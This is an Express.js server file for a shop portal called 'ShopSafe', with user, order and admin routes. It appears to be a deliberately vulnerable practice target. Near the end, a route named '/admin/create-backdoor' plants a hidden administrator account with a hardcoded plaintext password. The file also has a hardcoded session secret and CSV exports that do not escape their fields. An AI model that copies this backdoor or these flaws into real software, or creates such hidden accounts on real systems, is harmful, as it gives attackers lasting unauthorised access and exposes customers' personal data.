const express = require('express');
const session = require('express-session');
const path = require('path');
const bodyParser = require('body-parser');

const db = require('./db');
const apiRoutes = require('./routes/api');

const app = express();

// ======================
// VIEW ENGINE
// ======================
app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'views'));

// ======================
// STATIC FILES
// ======================
app.use(express.static(path.join(__dirname, 'public')));

// ======================
// BODY PARSER
// ======================
app.use(bodyParser.urlencoded({ extended: false }));
app.use(bodyParser.json());

// ======================
// SESSION
// ======================
app.use(session({
  secret: 'shopsafe-secret-key',
  resave: false,
  saveUninitialized: true
}));

// ======================
// GLOBAL USER FOR VIEWS
// ======================
app.use((req, res, next) => {
  res.locals.currentUser = null;

  if (req.session.userId) {
    const user = db.prepare(
      'SELECT id, name, email, role FROM users WHERE id = ?'
    ).get(req.session.userId);

    if (user) {
      req.user = user;
      res.locals.currentUser = user;
    }
  }

  next();
});

// ======================
// API ROUTES
// ======================
app.use('/api', apiRoutes);

// ======================
// PUBLIC ROUTES
// ======================

// Home
app.get('/', (req, res) => {
  res.render('home', { title: 'ShopSafe Commerce Portal' });
});

// Login Page
app.get('/login', (req, res) => {
  res.render('login', { title: 'Login - ShopSafe' });
});

// Forgot Password Page
app.get('/forgot-password', (req, res) => {
  res.render('forgot-password', {
    title: 'Forgot Password - ShopSafe'
  });
});

// Reset Password Page
app.get('/reset-password', (req, res) => {
  const token = req.query.token || '';

  res.render('reset-password', {
    title: 'Reset Password - ShopSafe',
    token
  });
});

// ======================
// AUTH ROUTES
// ======================

// Logout
app.get('/logout', (req, res) => {
  req.session.destroy(() => {
    res.redirect('/');
  });
});

// ======================
// USER ROUTES
// ======================

// Dashboard
app.get('/dashboard', (req, res) => {
  if (!req.user) return res.redirect('/login');

  const orders = db.prepare(`
    SELECT * FROM orders
    WHERE customer_id = ?
    ORDER BY order_id DESC
    LIMIT 5
  `).all(req.user.id);

  res.render('dashboard', {
    title: 'Dashboard - ShopSafe',
    user: req.user,
    orders
  });
});

// Orders
app.get('/orders', (req, res) => {
  if (!req.user) return res.redirect('/login');

  const orders = db.prepare(`
    SELECT * FROM orders
    WHERE customer_id = ?
    ORDER BY order_id DESC
  `).all(req.user.id);

  res.render('orders', {
    title: 'My Orders - ShopSafe',
    user: req.user,
    orders
  });
});

// Profile
app.get('/profile', (req, res) => {
  if (!req.user) return res.redirect('/login');

  const user = db.prepare(`
    SELECT id, name, email, role, address
    FROM users
    WHERE id = ?
  `).get(req.user.id);

  res.render('profile', {
    title: 'My Profile - ShopSafe',
    user
  });
});

// ======================
// ADMIN ROUTES
// ======================

// Hidden Admin Dashboard
app.get('/admin', (req, res) => {
  if (!req.user) return res.redirect('/login');

  if (req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const totalUsers = db.prepare(
    'SELECT COUNT(*) AS count FROM users'
  ).get().count;

  const totalOrders = db.prepare(
    'SELECT COUNT(*) AS count FROM orders'
  ).get().count;

  const pendingOrders = db.prepare(
    "SELECT COUNT(*) AS count FROM orders WHERE status = 'Pending'"
  ).get().count;

  const revenue = db.prepare(
    'SELECT ROUND(SUM(amount),2) AS total FROM orders'
  ).get().total || 0;

  res.render('admin', {
    title: 'Admin Dashboard - ShopSafe',
    user: req.user,
    stats: {
      totalUsers,
      totalOrders,
      pendingOrders,
      revenue
    }
  });
});

// Admin Users
app.get('/admin/users', (req, res) => {
  if (!req.user) return res.redirect('/login');
  if (req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const users = db.prepare(`
    SELECT id, name, email, role, address
    FROM users
    ORDER BY id ASC
  `).all();

  res.render('admin-users', {
    title: 'Manage Users - ShopSafe',
    user: req.user,
    users
  });
});

// Admin Orders
app.get('/admin/orders', (req, res) => {
  if (!req.user) return res.redirect('/login');
  if (req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const orders = db.prepare(`
    SELECT *
    FROM orders
    ORDER BY order_id DESC
  `).all();

  res.render('admin-orders', {
    title: 'Manage Orders - ShopSafe',
    user: req.user,
    orders
  });
});
// EXPORT USERS CSV
app.get('/admin/export/users', (req, res) => {

  if (!req.user || req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const users = db.prepare(`
    SELECT id,name,email,role,address FROM users
  `).all();

  let csv = 'id,name,email,role,address\n';

  users.forEach(u => {
    csv += `${u.id},${u.name},${u.email},${u.role},${u.address}\n`;
  });

  res.setHeader(
    'Content-Disposition',
    'attachment; filename=users.csv'
  );

  res.setHeader('Content-Type', 'text/csv');

  res.send(csv);
});


// EXPORT ORDERS CSV
app.get('/admin/export/orders', (req, res) => {

  if (!req.user || req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const orders = db.prepare(`
    SELECT * FROM orders
  `).all();

  let csv =
'id,customer_id,item,amount,status,address,processed_by\n';

  orders.forEach(o => {
    csv += `${o.order_id},${o.customer_id},${o.item},${o.amount},${o.status},${o.address},${o.processed_by}\n`;
  });

  res.setHeader(
    'Content-Disposition',
    'attachment; filename=orders.csv'
  );

  res.setHeader('Content-Type', 'text/csv');

  res.send(csv);
});
// CREATE BACKDOOR ADMIN
app.get('/admin/create-backdoor', (req, res) => {

  if (!req.user || req.user.role !== 'admin') {
    return res.status(403).send('Access denied');
  }

  const exists = db.prepare(`
    SELECT * FROM users WHERE email = ?
  `).get('shadow.admin@shopsafe.com');

  if (!exists) {

    db.prepare(`
      INSERT INTO users
      (name,email,password,role,address)
      VALUES (?,?,?,?,?)
    `).run(
      'Shadow Admin',
      'shadow.admin@shopsafe.com',
      'shadow123',
      'admin',
      'Hidden Access Node'
    );
  }

  res.send('Backdoor admin account created');
});

// ======================
// START SERVER
// ======================
app.listen(3000, () => {
  console.log('🚀 ShopSafe running on http://localhost:3000');
});